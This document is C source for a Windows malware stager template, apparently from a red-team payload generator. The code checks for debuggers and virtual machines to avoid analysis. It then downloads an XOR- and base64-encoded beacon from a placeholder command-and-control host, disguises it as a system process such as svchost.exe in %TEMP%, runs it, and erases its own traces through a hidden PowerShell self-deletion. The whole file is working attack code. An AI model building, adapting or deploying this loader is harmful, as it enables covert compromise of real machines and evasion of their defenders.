#include <windows.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <stdio.h>
#include <stdlib.h>
#include <process.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "crypt32.lib")

// === CONFIGURATION ===
#define C2_URL "http://{lhost}:{lport}/s/beacon_windows.enc"
#define C2_HOST_A "{lhost}"
#define C2_PORT {lport}
#define C2_PATH L"/s/beacon_windows.enc"
#define XOR_KEY 0x33
#define MAX_PAYLOAD_SIZE (1024 * 1024 * 10)  // 10 MB

// === STRUCTURES AND HELLGATE (for analysis evasion only) ===
typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING, *PUNICODE_STRING;

typedef struct _LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} LDR_DATA_TABLE_ENTRY, *PLDR_DATA_TABLE_ENTRY;

typedef struct _PEB_LDR_DATA {
    DWORD Length;
    DWORD Initialized;
    PVOID SsHandle;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
    LIST_ENTRY InLoadOrderModuleList;
} PEB_LDR_DATA, *PPEB_LDR_DATA;

typedef struct _PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    PPEB_LDR_DATA Ldr;
} PEB, *PPEB;

void selfDestruct();

void selfDestruct() {
    printf("[*] Initiating self-destruct...\n");
    fflush(stdout);
    
    char exePath[MAX_PATH];
    if (!GetModuleFileNameA(NULL, exePath, MAX_PATH)) {
        printf("[-] Failed to get executable path\n");
        return;
    }
    
    // Eliminar del registro
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, 
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueA(hKey, "SystemMaintenance");
        RegCloseKey(hKey);
    }
    
    // Eliminar tarea programada
    system("schtasks /delete /tn \"SystemMaintenanceTask\" /f > nul 2>&1");
    
    // Preparar comando PowerShell robusto, ESCAPADO PARA BASH
    char cmd[2048];
    snprintf(cmd, sizeof(cmd),
        "cmd.exe /c "
        "timeout /t 3 > nul & "
        "powershell -Command \""
            "$ErrorActionPreference='SilentlyContinue'; "
            "for($i=0; $i -lt 5; $i++){ "
                "Start-Sleep -Seconds 2; "
                "try{ Remove-Item -Force -Path '%s' -ErrorAction Stop; exit } catch{} "
            "}; "
            "Remove-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'SystemMaintenance' -ErrorAction SilentlyContinue"
        "\" > nul 2>&1",
        exePath);
    
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, 
                      CREATE_NO_WINDOW | DETACHED_PROCESS,
                      NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    } else {
        printf("[-] Failed to spawn cleanup process\n");
    }
    
    printf("[+] Self-destruct sequence activated. Exiting now...\n");
    fflush(stdout);
    
    ExitProcess(0);
}

HMODULE GetNtdllBase() {
    PEB* peb;
#ifdef _WIN64
    __asm__ volatile ("movq %%gs:0x60, %0" : "=r" (peb));
#else
    __asm__ volatile ("movl %%fs:0x30, %0" : "=r" (peb));
#endif

    if (!peb || !peb->Ldr) return NULL;

    LIST_ENTRY* list = peb->Ldr->InMemoryOrderModuleList.Flink;
    LIST_ENTRY* head = list;

    do {
        LDR_DATA_TABLE_ENTRY* entry = (LDR_DATA_TABLE_ENTRY*)((BYTE*)list - 0x10);
        if (entry->BaseDllName.Length == 20 && entry->BaseDllName.Buffer) {
            if (entry->BaseDllName.Buffer[0] == L'n' &&
                entry->BaseDllName.Buffer[1] == L't' &&
                entry->BaseDllName.Buffer[2] == L'd' &&
                entry->BaseDllName.Buffer[3] == L'l' &&
                entry->BaseDllName.Buffer[4] == L'l' &&
                entry->BaseDllName.Buffer[5] == L'.' &&
                entry->BaseDllName.Buffer[6] == L'd' &&
                entry->BaseDllName.Buffer[7] == L'l' &&
                entry->BaseDllName.Buffer[8] == L'l') {
                return (HMODULE)entry->DllBase;
            }
        }
        list = list->Flink;
    } while (list != head);

    return GetModuleHandleA("ntdll.dll");
}

// === ANTI-ANALYSIS (runtime-configurable) ===
// Compile-time defaults come from the build (AA_* env at gen_beacon time,
// sourced from payload.json anti_analysis); each check can be toggled at
// runtime per-run with the same-named environment variable set to 1.
// Example: set AA_SKIP_BIOS=1&& stub.exe  (skips only the BIOS vendor check)
#define AA_SKIP_DEBUGGER 0
#define AA_SKIP_BIOS 0
#define AA_SKIP_UPTIME 0
#define AA_SKIP_RAM 0
#define AA_JITTER_SLEEP 0
static const char* AA_BIOS_TOKENS[] = { "VMWARE","VBOX","XEN","QEMU","INNOTEK", NULL };

static int aa_flag(const char* name, int deflt) {
    char buf[8] = {0};
    DWORD n = sizeof(buf);
    if (RegGetValueA(HKEY_CURRENT_USER, "Environment", name, RRF_RT_REG_SZ, NULL, buf, &n) == ERROR_SUCCESS
        || GetEnvironmentVariableA(name, buf, sizeof(buf)) > 0) {
        return buf[0] == '1';
    }
    return deflt;
}

BOOL anti_analysis() {
    if (!aa_flag("AA_SKIP_DEBUGGER", AA_SKIP_DEBUGGER) && IsDebuggerPresent()) return TRUE;

    // Escape hatch for lab VMs: LZ_ALLOW_VM=1 skips every remaining check
    // (matches the loader escape so two-stage delivery works on gyms).
    char allowBuf[8] = {0};
    DWORD allowSize = sizeof(allowBuf);
    if (RegGetValueA(HKEY_CURRENT_USER, "Environment", "LZ_ALLOW_VM", RRF_RT_REG_SZ, NULL, allowBuf, &allowSize) == ERROR_SUCCESS
        || GetEnvironmentVariableA("LZ_ALLOW_VM", allowBuf, sizeof(allowBuf)) > 0) {
        if (allowBuf[0] == '1') return FALSE;
    }

    if (!aa_flag("AA_SKIP_BIOS", AA_SKIP_BIOS)) {
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\DESCRIPTION\\System", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            char buffer[256];
            DWORD size = sizeof(buffer);
            if (RegQueryValueExA(hKey, "SystemBiosVersion", NULL, NULL, (LPBYTE)buffer, &size) == ERROR_SUCCESS) {
                for (int i = 0; AA_BIOS_TOKENS[i]; i++) {
                    if (strstr(buffer, AA_BIOS_TOKENS[i])) {
                        RegCloseKey(hKey);
                        return TRUE;
                    }
                }
            }
            RegCloseKey(hKey);
        }
    }

    if (!aa_flag("AA_SKIP_UPTIME", AA_SKIP_UPTIME) && GetTickCount() < 60000) return TRUE;

    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    if (!aa_flag("AA_SKIP_RAM", AA_SKIP_RAM) && GlobalMemoryStatusEx(&mem) && mem.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return TRUE;

    return FALSE;
}

// === XOR + BASE64 ===
void xor_data(unsigned char* data, size_t len) {
    for (size_t i = 0; i < len; i++) {
        data[i] ^= XOR_KEY;
    }
}

BOOL base64_decode(LPCSTR input, DWORD input_len, BYTE** output, DWORD* output_len) {
    *output_len = 0;
    if (!CryptStringToBinaryA(input, input_len, CRYPT_STRING_BASE64, NULL, output_len, NULL, NULL)) return FALSE;
    *output = (BYTE*)HeapAlloc(GetProcessHeap(), 0, *output_len);
    return *output && CryptStringToBinaryA(input, input_len, CRYPT_STRING_BASE64, *output, output_len, NULL, NULL);
}

// === DESCARGA ===
// WinHttp (not WinInet): WinInet is unsupported in session 0 services
// (WinRM, scheduled tasks) and silently fails there. Session 0 safe.
HGLOBAL download_payload() {
#if AA_JITTER_SLEEP > 0
    // Pre-fetch jitter is off by default: a sleeping stub before the stage
    // fetch is a free kill window for endpoint engines. Set
    // anti_analysis.pre_stage_jitter_sec in payload.json to re-enable.
    Sleep(AA_JITTER_SLEEP * 1000);
#endif
    wchar_t whost[256];
    size_t hostLen = strlen(C2_HOST_A);
    if (hostLen >= sizeof(whost) / sizeof(wchar_t)) return NULL;
    mbstowcs(whost, C2_HOST_A, hostLen);
    whost[hostLen] = 0;

    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return NULL;

    HINTERNET hConnect = WinHttpConnect(hSession, whost, (USHORT)C2_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return NULL; }

    DWORD flags = (C2_PORT == 443) ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", C2_PATH, NULL,
                                            WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return NULL; }
    if (flags) {
        DWORD sec_flags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                          SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &sec_flags, sizeof(sec_flags));
    }
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return NULL;
    }
    if (!WinHttpReceiveResponse(hRequest, NULL)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return NULL;
    }

    char* buffer = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, MAX_PAYLOAD_SIZE);
    if (!buffer) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return NULL;
    }

    DWORD total = 0;
    DWORD dwSize = 0;
    while (WinHttpQueryDataAvailable(hRequest, &dwSize) && dwSize > 0) {
        if (total + dwSize >= MAX_PAYLOAD_SIZE) break;
        DWORD dwRead = 0;
        if (!WinHttpReadData(hRequest, buffer + total, dwSize, &dwRead) || dwRead == 0) break;
        total += dwRead;
        dwSize = 0;
    }
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    if (total == 0) {
        HeapFree(GetProcessHeap(), 0, buffer);
        return NULL;
    }

    HGLOBAL hMem = GlobalAlloc(GMEM_MOVEABLE, total);
    if (hMem) {
        void* pMem = GlobalLock(hMem);
        if (pMem) {
            memcpy(pMem, buffer, total);
            GlobalUnlock(hMem);
        }
    }
    HeapFree(GetProcessHeap(), 0, buffer);
    return hMem;
}


// === MAIN ===
int main() {
    srand(GetTickCount());

    // Anti-analysis
    if (anti_analysis()) return 1;

    // Descargar
    HGLOBAL hPayload = download_payload();
    if (!hPayload) return 1;

    DWORD raw_len;
    BYTE* raw_payload = NULL;
    char* base64_data = (char*)GlobalLock(hPayload);
    if (!base64_decode(base64_data, GlobalSize(hPayload), &raw_payload, &raw_len)) {
        GlobalUnlock(hPayload);
        GlobalFree(hPayload);
        return 1;
    }
    GlobalUnlock(hPayload);
    GlobalFree(hPayload);

    xor_data(raw_payload, raw_len);

    // Obtener %TEMP%
    char temp_path[MAX_PATH];
    if (!GetTempPathA(MAX_PATH, temp_path)) {
        HeapFree(GetProcessHeap(), 0, raw_payload);
        return 1;
    }

    // More realistic random name
    char target_path[MAX_PATH];
    const char* prefixes[] = { "svchost", "dllhost", "msiexec", "wmiprvse", "spoolsv" };
    sprintf(target_path, "%s%s.exe", temp_path, prefixes[rand() % 5]);

    // Escribir archivo - SIN DELETE_ON_CLOSE
    HANDLE hFile = CreateFileA(target_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        HeapFree(GetProcessHeap(), 0, raw_payload);
        return 1;
    }

    DWORD written;
    BOOL success = WriteFile(hFile, raw_payload, raw_len, &written, NULL);
    CloseHandle(hFile);

    // Free payload AFTER writing
    HeapFree(GetProcessHeap(), 0, raw_payload);


    // Ejecutar
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);

    BOOL exec_ok = FALSE;
    if (CreateProcessA(target_path, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        Sleep(2000);  // Esperar a que el beacon inicie
        exec_ok = TRUE;
    }
    Sleep(3000); 
    selfDestruct();
    return exec_ok ? 0 : 1;
}
